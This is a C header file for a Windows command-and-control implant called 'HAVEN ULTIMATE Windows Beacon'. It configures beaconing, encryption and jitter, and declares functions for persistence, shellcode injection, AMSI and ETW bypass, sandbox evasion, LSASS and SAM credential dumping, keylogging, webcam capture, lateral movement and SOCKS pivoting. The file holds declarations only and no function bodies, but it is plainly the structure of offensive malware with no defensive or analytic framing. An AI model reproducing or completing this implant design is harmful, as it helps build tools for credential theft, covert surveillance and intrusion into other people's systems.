/*
 * beacon.h — Windows Implant Header
 * HAVEN ULTIMATE Windows Beacon
 */

#ifndef BEACON_H
#define BEACON_H

#include <windows.h>
#include <wininet.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>
#include <tlhelp32.h>
#include <psapi.h>
#include <wincrypt.h>
#include <shlwapi.h>
#include <shellapi.h>
#include <wtsapi32.h>
#include <userenv.h>

#pragma comment(lib, "wininet.lib")
#pragma comment(lib, "ws2_32.lib")
#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "crypt32.lib")
#pragma comment(lib, "shlwapi.lib")
#pragma comment(lib, "wtsapi32.lib")
#pragma comment(lib, "userenv.lib")

// ─── Configuration ────────────────────────────────────────────
#ifndef SERVER
#define SERVER "127.0.0.1"
#endif

#ifndef PORT
#define PORT 80
#endif

#ifndef PATH
#define PATH "/beacon/"
#endif

#ifndef ENCRYPTION_KEY
#define ENCRYPTION_KEY 0xAA
#endif

#ifndef SLEEP_DEFAULT
#define SLEEP_DEFAULT 60
#endif

#ifndef JITTER_DEFAULT
#define JITTER_DEFAULT 30
#endif

#ifndef MAX_TASKS
#define MAX_TASKS 10
#endif

#ifndef MAX_RESULT_SIZE
#define MAX_RESULT_SIZE 1048576  // 1MB
#endif

// ─── Status Codes ─────────────────────────────────────────────
#define STATUS_SUCCESS        0
#define STATUS_ERROR         -1
#define STATUS_NO_TASKS       1
#define STATUS_RETRY         2

// ─── Function Declarations ────────────────────────────────────

// Core beacon functions
int beacon_main(void);
void beacon_cleanup(void);
int beacon_heartbeat(void);
int beacon_checkin(void);

// Communication functions
int beacon_communicate(const char* data, char** response);
int beacon_send_result(int task_id, const char* result, const char* error);

// Task handling
int beacon_process_tasks(const char* tasks_json);
int beacon_execute_command(const char* cmd, char** result);

// Encryption
void xor_encrypt(unsigned char* data, int len, unsigned char key);
char* base64_encode(const unsigned char* input, int len);
unsigned char* base64_decode(const char* input, int* out_len);

// System info
char* get_system_info(void);
char* get_network_info(void);
char* get_process_list(void);

// Persistence
int install_persistence(void);
int remove_persistence(void);
int registry_persist(const char* key, const char* value);
int schtask_persist(const char* name, const char* trigger);

// Injection
int inject_shellcode(DWORD pid, const unsigned char* shellcode, int size);
int inject_reflective(const char* dll_path);
int inject_apc(DWORD pid, const unsigned char* shellcode, int size);

// Evasion
int amsi_bypass(void);
int etw_bypass(void);
int sandbox_detect(void);
int vm_detect(void);

// Post-exploitation
int dump_lsass(void);
int dump_sam(void);
int extract_hashes(void);
int keylogger_start(void);
int keylogger_stop(void);
int screenshot(void);
int webcam_capture(void);

// Lateral movement
int smb_exec(const char* target, const char* command);
int wmi_exec(const char* target, const char* command);
int psexec_exec(const char* target, const char* command);
int winrm_exec(const char* target, const char* command);

// Pivoting
int start_socks_proxy(int port);
int start_port_forward(int local_port, const char* remote_host, int remote_port);

// Utility
char* generate_id(void);
void sleep_with_jitter(int base_sleep, int jitter_percent);
int is_admin(void);
int elevate_privileges(void);
char* get_temp_path(void);

// ─── Global Variables ─────────────────────────────────────────
extern char g_implant_id[17];
extern int g_sleep_interval;
extern int g_jitter_percent;
extern int g_running;
extern HINTERNET g_hSession;
extern HANDLE g_hMutex;
extern char* g_beacon_folder;
extern char* g_temp_path;

#endif /* BEACON_H */
